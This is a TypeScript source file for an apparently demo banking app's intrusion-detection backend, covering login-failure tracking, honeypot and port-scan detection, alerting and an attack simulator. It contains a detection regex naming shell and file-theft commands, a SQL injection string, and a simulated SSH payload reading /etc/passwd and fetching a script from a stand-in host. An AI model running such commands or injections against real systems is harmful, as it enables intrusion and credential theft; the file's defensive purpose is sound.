import { Response } from 'express';
import {
  AlertStatus,
  data,
  HoneypotEvent,
  save,
  SecurityAlert,
  SecurityEvent,
  Severity,
  SimulationRecord,
  uid,
} from '../database/db';

type SseClient = { id: string; res: Response };
const sseClients = new Map<string, SseClient>();

// Sliding-window trackers for rule-based detection
const adminFailWindow = new Map<string, number[]>();
const customerFailWindow = new Map<string, number[]>();
const honeypotWindow = new Map<string, number[]>();
const portScanWindow = new Map<string, { ts: number; port: number }[]>();
const unauthWindow = new Map<string, number[]>();

const PAYLOAD_SIGNATURES: { pattern: RegExp; label: string }[] = [
  { pattern: /('|\bOR\b|\bUNION\b).*(=|\bSELECT\b)/i, label: 'SQL Injection Pattern' },
  { pattern: /<script|onerror=|onload=|javascript:/i, label: 'XSS Script Probe' },
  { pattern: /(\.\.\/|\.\.\\|\/etc\/passwd|\/etc\/shadow)/i, label: 'Path Traversal / Sensitive File Probe' },
  { pattern: /(cat\s+\/|wget\s+http|curl\s+http|rm\s+-rf|nc\s+-e|chmod\s+\+x|whoami|;\s*sh\b)/i, label: 'Shell Command Injection Probe' },
];

export function detectPayloadPattern(input?: string): { matched: boolean; rule: string } {
  const s = String(input || '').trim();
  if (!s) return { matched: false, rule: 'None' };
  for (const sig of PAYLOAD_SIGNATURES) {
    if (sig.pattern.test(s)) return { matched: true, rule: sig.label };
  }
  return { matched: false, rule: 'None' };
}

export function normalizeIp(raw?: string): string {
  const ip = String(raw || '').replace(/^::ffff:/, '').trim();
  if (!ip || ip === '::1') return '127.0.0.1';
  return ip;
}

export function geoForIp(ip: string): string {
  const clean = normalizeIp(ip);
  if (clean === '127.0.0.1' || clean.startsWith('10.') || clean.startsWith('192.168.')) {
    return 'Localhost / Internal Lab Network';
  }
  if (clean.startsWith('198.51.100.')) return 'Frankfurt, DE (Simulated Threat IP)';
  if (clean.startsWith('203.0.113.')) return 'Singapore, SG (Simulated Scanner IP)';
  if (clean.startsWith('192.0.2.')) return 'Ashburn, US (Simulated Botnet IP)';
  return 'External / Unknown Region';
}

function pruneWindow(timestamps: number[], windowSec: number): number[] {
  const cutoff = Date.now() - windowSec * 1000;
  return timestamps.filter(t => t >= cutoff);
}

export function registerSseClient(res: Response): string {
  const id = uid();
  sseClients.set(id, { id, res });
  return id;
}

export function unregisterSseClient(id: string) {
  sseClients.delete(id);
}

export function broadcastSse(eventName: string, payload: any) {
  const dataStr = `event: ${eventName}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const [id, client] of sseClients.entries()) {
    try {
      client.res.write(dataStr);
    } catch {
      sseClients.delete(id);
    }
  }
}

export function recordSecurityEvent(input: Omit<SecurityEvent, 'id' | 'timestamp' | 'geoLocation'> & { timestamp?: string }): SecurityEvent {
  const ev: SecurityEvent = {
    id: 'EVT-' + uid().toUpperCase(),
    timestamp: input.timestamp || new Date().toISOString(),
    geoLocation: geoForIp(input.sourceIp),
    ...input,
  };
  data().securityEvents.unshift(ev);
  data().securityEvents = data().securityEvents.slice(0, 2000);
  broadcastSse('security-event', ev);
  return ev;
}

export function createSecurityAlert(params: {
  event: SecurityEvent;
  title: string;
  message: string;
}): SecurityAlert {
  const alert: SecurityAlert = {
    id: 'ALT-' + uid().toUpperCase(),
    eventId: params.event.id,
    title: params.title,
    message: params.message,
    attackType: params.event.attackType,
    target: params.event.target,
    sourceIp: params.event.sourceIp,
    severity: params.event.severity,
    timestamp: params.event.timestamp,
    status: 'New',
    isSimulation: params.event.isSimulation,
    history: [
      {
        at: params.event.timestamp,
        actor: 'Detection Engine',
        status: 'New',
        note: `Triggered by rule: ${params.event.ruleTriggered}`,
      },
    ],
  };
  data().securityAlerts.unshift(alert);
  data().securityAlerts = data().securityAlerts.slice(0, 1000);
  broadcastSse('security-alert', alert);
  return alert;
}

export function updateAlertStatus(
  alertId: string,
  status: AlertStatus,
  actorName: string,
  note?: string
): SecurityAlert | null {
  const alert = data().securityAlerts.find(a => a.id === alertId);
  if (!alert) return null;
  const now = new Date().toISOString();
  alert.status = status;
  if (status === 'Acknowledged') {
    alert.acknowledgedAt = now;
    alert.acknowledgedBy = actorName;
  } else if (status === 'Investigating') {
    alert.investigatedAt = now;
    alert.investigatedBy = actorName;
    if (note) alert.investigationNotes = note;
  } else if (status === 'Resolved') {
    alert.resolvedAt = now;
    alert.resolvedBy = actorName;
    if (note) alert.resolutionNotes = note;
  }
  alert.history ||= [];
  alert.history.unshift({ at: now, actor: actorName, status, note });

  // Sync linked event status as well
  const ev = data().securityEvents.find(e => e.id === alert.eventId);
  if (ev) ev.status = status;

  save();
  broadcastSse('security-alert-updated', alert);
  return alert;
}

export function trackAdminLoginFailure(params: {
  sourceIp: string;
  attemptedEmail: string;
  reason?: string;
  isSimulation?: boolean;
}) {
  const cfg = data().securityConfig;
  const ip = normalizeIp(params.sourceIp);
  const email = String(params.attemptedEmail || 'unknown').slice(0, 80).toLowerCase();
  const list = pruneWindow(adminFailWindow.get(ip) || [], cfg.windowSeconds);
  list.push(Date.now());
  adminFailWindow.set(ip, list);

  const count = list.length;
  const isBrute = count >= cfg.adminBruteForceThreshold;
  const payloadCheck = detectPayloadPattern(email);
  const severity: Severity = payloadCheck.matched || isBrute ? 'HIGH' : count >= 2 ? 'MEDIUM' : 'LOW';
  const attackType = payloadCheck.matched
    ? 'Suspicious Payload on Admin Login'
    : isBrute
    ? params.isSimulation
      ? 'Brute Force Simulation'
      : 'Admin Brute Force Attempt'
    : 'Failed Admin Login Attempt';

  const ev = recordSecurityEvent({
    category: 'Admin Authentication',
    attackType,
    target: 'Admin Login',
    sourceIp: ip,
    severity,
    status: 'New',
    attemptedUsername: email,
    service: 'HTTPS Admin Auth',
    port: 4000,
    detail:
      params.reason ||
      `${count} failed admin login attempt(s) within ${cfg.windowSeconds}s window for "${email}".`,
    isSimulation: !!params.isSimulation,
    ruleTriggered: payloadCheck.matched
      ? payloadCheck.rule
      : isBrute
      ? `Admin Brute Force Threshold (>= ${cfg.adminBruteForceThreshold} attempts / ${cfg.windowSeconds}s)`
      : 'Admin Login Failure Monitor',
    metadata: { attemptCountInWindow: count, windowSeconds: cfg.windowSeconds },
  });

  let alert: SecurityAlert | null = null;
  if (severity === 'HIGH' || severity === 'MEDIUM') {
    alert = createSecurityAlert({
      event: ev,
      title: severity === 'HIGH' ? 'CRITICAL SECURITY ALERT' : 'SECURITY WARNING',
      message:
        severity === 'HIGH'
          ? `Unauthorized activity detected against the Citris Banking administrator login (${count} failed attempts from ${ip}).`
          : `Suspicious administrator login failures detected from ${ip} for "${email}".`,
    });
  }
  save();
  return { event: ev, alert, attemptCount: count };
}

export function trackCustomerLoginFailure(params: {
  sourceIp: string;
  attemptedEmail: string;
  customerId?: string;
  isSimulation?: boolean;
}) {
  const cfg = data().securityConfig;
  const ip = normalizeIp(params.sourceIp);
  const email = String(params.attemptedEmail || 'unknown').slice(0, 80).toLowerCase();
  const key = `${ip}|${email}`;
  const list = pruneWindow(customerFailWindow.get(key) || [], cfg.windowSeconds);
  list.push(Date.now());
  customerFailWindow.set(key, list);

  const count = list.length;
  const suspicious = count >= 3;
  const severity: Severity = count >= 5 ? 'HIGH' : suspicious ? 'MEDIUM' : 'LOW';

  const ev = recordSecurityEvent({
    category: 'Customer Authentication',
    attackType: suspicious ? 'Suspicious Customer Login' : 'Customer Login Failure',
    target: 'Customer Login',
    sourceIp: ip,
    severity,
    status: 'New',
    attemptedUsername: email,
    service: 'HTTPS Customer Auth',
    port: 4000,
    detail: `Failed customer login attempt #${count} for "${email}"${params.customerId ? ` (${params.customerId})` : ''}.`,
    isSimulation: !!params.isSimulation,
    ruleTriggered: suspicious ? 'Repeated Customer Login Failure (>= 3 attempts)' : 'Customer Auth Monitor',
    metadata: { customerId: params.customerId || null, attemptCount: count },
  });

  let alert: SecurityAlert | null = null;
  if (suspicious) {
    alert = createSecurityAlert({
      event: ev,
      title: severity === 'HIGH' ? 'CRITICAL SECURITY ALERT' : 'SUSPICIOUS CUSTOMER LOGIN',
      message: `Multiple failed login attempts (${count}) detected for customer account "${email}" from ${ip}.`,
    });
  }
  save();
  return { event: ev, alert };
}

export function trackUnauthorizedRouteAccess(params: {
  sourceIp: string;
  path: string;
  actorRole: string;
  actorEmail?: string;
  isSimulation?: boolean;
}) {
  const cfg = data().securityConfig;
  const ip = normalizeIp(params.sourceIp);
  const list = pruneWindow(unauthWindow.get(ip) || [], cfg.windowSeconds);
  list.push(Date.now());
  unauthWindow.set(ip, list);

  const isPrivEsc = params.actorRole === 'customer';
  const severity: Severity = isPrivEsc || list.length >= cfg.unauthorizedAccessThreshold ? 'HIGH' : 'MEDIUM';

  const ev = recordSecurityEvent({
    category: 'Unauthorized Access',
    attackType: isPrivEsc ? 'Privilege Escalation Attempt' : 'Unauthorized Admin Route Probe',
    target: params.path,
    sourceIp: ip,
    severity,
    status: 'New',
    attemptedUsername: params.actorEmail || params.actorRole,
    service: 'Admin API Guard',
    port: 4000,
    detail: `Blocked ${params.actorRole} access to protected route ${params.path} from ${ip}.`,
    isSimulation: !!params.isSimulation,
    ruleTriggered: isPrivEsc ? 'Customer-to-Admin RBAC Violation' : 'Protected Admin Route Monitor',
    metadata: { route: params.path, actorRole: params.actorRole, hitCount: list.length },
  });

  const alert = createSecurityAlert({
    event: ev,
    title: severity === 'HIGH' ? 'CRITICAL SECURITY ALERT' : 'UNAUTHORIZED ACCESS ALERT',
    message: `Blocked ${params.actorRole} request to protected admin endpoint ${params.path} from ${ip}.`,
  });

  save();
  return { event: ev, alert };
}

export function trackHoneypotInteraction(params: {
  service: 'SSH' | 'FTP' | 'Telnet' | 'HTTP Mock Banking Login';
  port: number;
  sourceIp: string;
  attemptedUsername?: string;
  commandOrPayload?: string;
  userAgent?: string;
  isSimulation?: boolean;
}) {
  const cfg = data().securityConfig;
  const ip = normalizeIp(params.sourceIp);
  const username = String(params.attemptedUsername || 'anonymous').slice(0, 80);
  const cmd = params.commandOrPayload ? String(params.commandOrPayload).slice(0, 200) : undefined;

  const list = pruneWindow(honeypotWindow.get(ip) || [], cfg.windowSeconds);
  list.push(Date.now());
  honeypotWindow.set(ip, list);

  const payloadCheck = detectPayloadPattern(`${username} ${cmd || ''}`);
  const isBurst = list.length >= cfg.honeypotBruteForceThreshold;

  let classification = 'Honeypot Decoy Interaction';
  let severity: Severity = 'MEDIUM';
  let rule = 'Low-Interaction Honeypot Trap';

  if (payloadCheck.matched) {
    classification = 'Suspicious Payload / Injection Probe';
    severity = 'HIGH';
    rule = payloadCheck.rule;
  } else if (isBurst) {
    classification = params.service === 'HTTP Mock Banking Login' ? 'Mock Banking Credential Stuffing' : `${params.service} Brute Force Probe`;
    severity = 'HIGH';
    rule = `Honeypot Rapid Request Threshold (>= ${cfg.honeypotBruteForceThreshold} / ${cfg.windowSeconds}s)`;
  } else if (['SSH', 'FTP', 'Telnet'].includes(params.service)) {
    classification = `${params.service} Decoy Service Probe`;
    severity = 'MEDIUM';
    rule = `Decoy Port ${params.port} (${params.service}) Access`;
  }

  const hpEvent: HoneypotEvent = {
    id: 'HP-' + uid().toUpperCase(),
    timestamp: new Date().toISOString(),
    service: params.service,
    port: params.port,
    sourceIp: ip,
    geoLocation: geoForIp(ip),
    attemptedUsername: username,
    passwordCaptured: '[REDACTED - NOT STORED]',
    commandOrPayload: cmd,
    classification,
    severity,
    isSimulation: !!params.isSimulation,
    userAgent: params.userAgent,
  };
  data().honeypotEvents.unshift(hpEvent);
  data().honeypotEvents = data().honeypotEvents.slice(0, 2000);

  const ev = recordSecurityEvent({
    category: 'Honeypot Detection',
    attackType: classification,
    target: `${params.service} (Port ${params.port})`,
    sourceIp: ip,
    severity,
    status: 'New',
    attemptedUsername: username,
    service: params.service,
    port: params.port,
    detail: `Honeypot captured ${params.service} probe for user "${username}"${cmd ? ` with payload "${cmd}"` : ''}. Raw password never stored.`,
    isSimulation: !!params.isSimulation,
    ruleTriggered: rule,
    metadata: { honeypotEventId: hpEvent.id, attemptCountInWindow: list.length },
  });

  let alert: SecurityAlert | null = null;
  if (cfg.autoAlertOnHoneypot) {
    alert = createSecurityAlert({
      event: ev,
      title: severity === 'HIGH' ? 'CRITICAL HONEYPOT ALERT' : 'HONEYPOT INTRUSION DETECTED',
      message: `${classification} on ${params.service} decoy (port ${params.port}) from ${ip} (username: "${username}").`,
    });
  }

  save();
  return { honeypotEvent: hpEvent, event: ev, alert };
}

export function trackPortScan(params: {
  sourceIp: string;
  ports: number[];
  isSimulation?: boolean;
}) {
  const cfg = data().securityConfig;
  const ip = normalizeIp(params.sourceIp);
  const now = Date.now();
  const cutoff = now - cfg.windowSeconds * 1000;
  const existing = (portScanWindow.get(ip) || []).filter(x => x.ts >= cutoff);
  params.ports.forEach(port => existing.push({ ts: now, port }));
  portScanWindow.set(ip, existing);

  const uniquePorts = Array.from(new Set(existing.map(x => x.port)));
  const isScan = uniquePorts.length >= cfg.portScanThreshold || params.ports.length >= 3;
  const severity: Severity = uniquePorts.length >= 4 ? 'HIGH' : isScan ? 'MEDIUM' : 'LOW';

  // Record decoy telemetry for each probed service port
  const serviceMap: Record<number, 'FTP' | 'SSH' | 'Telnet' | 'HTTP Mock Banking Login'> = {
    21: 'FTP',
    22: 'SSH',
    23: 'Telnet',
    8080: 'HTTP Mock Banking Login',
  };
  params.ports.forEach(port => {
    const svc = serviceMap[port] || 'SSH';
    const hp: HoneypotEvent = {
      id: 'HP-' + uid().toUpperCase(),
      timestamp: new Date().toISOString(),
      service: svc,
      port,
      sourceIp: ip,
      geoLocation: geoForIp(ip),
      attemptedUsername: 'port-probe',
      passwordCaptured: '[REDACTED - NOT STORED]',
      commandOrPayload: `SYN_SCAN_PROBE:${port}`,
      classification: 'Decoy Port Probe',
      severity,
      isSimulation: !!params.isSimulation,
    };
    data().honeypotEvents.unshift(hp);
  });
  data().honeypotEvents = data().honeypotEvents.slice(0, 2000);

  const ev = recordSecurityEvent({
    category: 'Port Scanning',
    attackType: 'Multi-Port Reconnaissance Scan',
    target: `Decoy Ports (${params.ports.join(', ')})`,
    sourceIp: ip,
    severity,
    status: 'New',
    service: 'DMZ Decoy Sensor',
    port: params.ports[0],
    detail: `Sequential probe detected across decoy ports [${params.ports.join(', ')}] from ${ip}.`,
    isSimulation: !!params.isSimulation,
    ruleTriggered: `Port Scan Threshold (>= ${cfg.portScanThreshold} ports / ${cfg.windowSeconds}s)`,
    metadata: { portsProbed: params.ports, uniquePortsInWindow: uniquePorts },
  });

  const alert = createSecurityAlert({
    event: ev,
    title: severity === 'HIGH' ? 'CRITICAL RECONNAISSANCE ALERT' : 'PORT SCAN DETECTED',
    message: `Port scanning detected across decoy services (${params.ports.join(', ')}) from ${ip}.`,
  });

  save();
  return { event: ev, alert };
}

export function runAttackSimulation(
  type: 'brute_force' | 'port_scan' | 'suspicious_login' | 'unauthorized_access' | 'suspicious_payload' | 'full_demo',
  initiatedBy: string
) {
  const events: SecurityEvent[] = [];
  const alerts: SecurityAlert[] = [];
  const steps: string[] = [];

  if (type === 'brute_force' || type === 'full_demo') {
    const ip = '198.51.100.24';
    steps.push('Attacker Simulation: Launching 4 rapid admin login attempts from 198.51.100.24');
    // Reset window so simulation consistently triggers the threshold cleanly
    adminFailWindow.delete(ip);
    for (let i = 1; i <= 4; i++) {
      const res = trackAdminLoginFailure({
        sourceIp: ip,
        attemptedEmail: `admin.probe${i}@citrisbank.test`,
        reason: `Simulated brute force attempt #${i} against Administrator Login`,
        isSimulation: true,
      });
      events.push(res.event);
      if (res.alert) alerts.push(res.alert);
    }
    steps.push('Detection Engine: Brute Force threshold crossed -> Severity escalated to HIGH');
  }

  if (type === 'port_scan' || type === 'full_demo') {
    const ip = '203.0.113.77';
    steps.push('Attacker Simulation: Scanning decoy banking infrastructure ports 21 (FTP), 22 (SSH), 23 (Telnet), 8080 (Mock HTTP)');
    portScanWindow.delete(ip);
    const res = trackPortScan({ sourceIp: ip, ports: [21, 22, 23, 8080], isSimulation: true });
    events.push(res.event);
    if (res.alert) alerts.push(res.alert);
    steps.push('Honeypot Endpoint & Detection Engine: Multi-port scan classified -> Alert dispatched');
  }

  if (type === 'suspicious_login' || type === 'full_demo') {
    const ip = '192.0.2.55';
    steps.push('Attacker Simulation: Credential stuffing probe on Mock Banking Login (/honeypot/login)');
    honeypotWindow.delete(ip);
    ['treasury_ops', 'vault_admin', 'citris_root'].forEach(uname => {
      const res = trackHoneypotInteraction({
        service: 'HTTP Mock Banking Login',
        port: 8080,
        sourceIp: ip,
        attemptedUsername: uname,
        isSimulation: true,
      });
      events.push(res.event);
      if (res.alert) alerts.push(res.alert);
    });
    steps.push('Event Logger: Usernames logged safely; raw passwords never stored');
  }

  if (type === 'unauthorized_access' || type === 'full_demo') {
    const ip = '198.51.100.89';
    steps.push('Attacker Simulation: Probing protected /api/admin/customers & /api/security/events without admin clearance');
    const res = trackUnauthorizedRouteAccess({
      sourceIp: ip,
      path: '/api/admin/customers',
      actorRole: 'customer',
      actorEmail: 'simulated.intruder@citris-demo.in',
      isSimulation: true,
    });
    events.push(res.event);
    if (res.alert) alerts.push(res.alert);
    steps.push('Detection Engine: RBAC privilege escalation attempt blocked and alerted');
  }

  if (type === 'suspicious_payload' || type === 'full_demo') {
    const ip = '203.0.113.19';
    steps.push('Attacker Simulation: Sending controlled benign signature payloads to Mock Banking Login & SSH decoy (non-executing)');
    const r1 = trackHoneypotInteraction({
      service: 'HTTP Mock Banking Login',
      port: 8080,
      sourceIp: ip,
      attemptedUsername: "admin' OR '1'='1",
      commandOrPayload: "SELECT * FROM users WHERE '1'='1'",
      isSimulation: true,
    });
    const r2 = trackHoneypotInteraction({
      service: 'SSH',
      port: 22,
      sourceIp: ip,
      attemptedUsername: 'root',
      commandOrPayload: 'cat /etc/passwd; wget http://decoy.invalid/probe.sh',
      isSimulation: true,
    });
    events.push(r1.event, r2.event);
    if (r1.alert) alerts.push(r1.alert);
    if (r2.alert) alerts.push(r2.alert);
    steps.push('Detection Engine: SQLi & Shell signature rules matched without executing payload');
  }

  steps.push('Admin Alert Popup & Security Dashboard: Real-time SSE notification delivered & persisted in db.json');

  const severities = events.map(e => e.severity);
  const highestSeverity: Severity = severities.includes('HIGH')
    ? 'HIGH'
    : severities.includes('MEDIUM')
    ? 'MEDIUM'
    : 'LOW';

  const labels: Record<string, string> = {
    brute_force: 'Brute Force Attack Simulation',
    port_scan: 'Port Scanning Simulation',
    suspicious_login: 'Suspicious Login Simulation',
    unauthorized_access: 'Unauthorized Access Simulation',
    suspicious_payload: 'Suspicious Payload Simulation',
    full_demo: 'Complete End-to-End Attack Demonstration',
  };

  const simRecord: SimulationRecord = {
    id: 'SIM-' + uid().toUpperCase(),
    timestamp: new Date().toISOString(),
    type,
    label: labels[type] || type,
    initiatedBy,
    eventsGenerated: events.length,
    alertsTriggered: alerts.length,
    highestSeverity,
    summary: `${labels[type]} generated ${events.length} security event(s) and triggered ${alerts.length} real-time admin alert(s).`,
    pipelineSteps: steps,
  };

  data().simulationHistory.unshift(simRecord);
  data().simulationHistory = data().simulationHistory.slice(0, 500);
  save();

  return { simulation: simRecord, events, alerts };
}
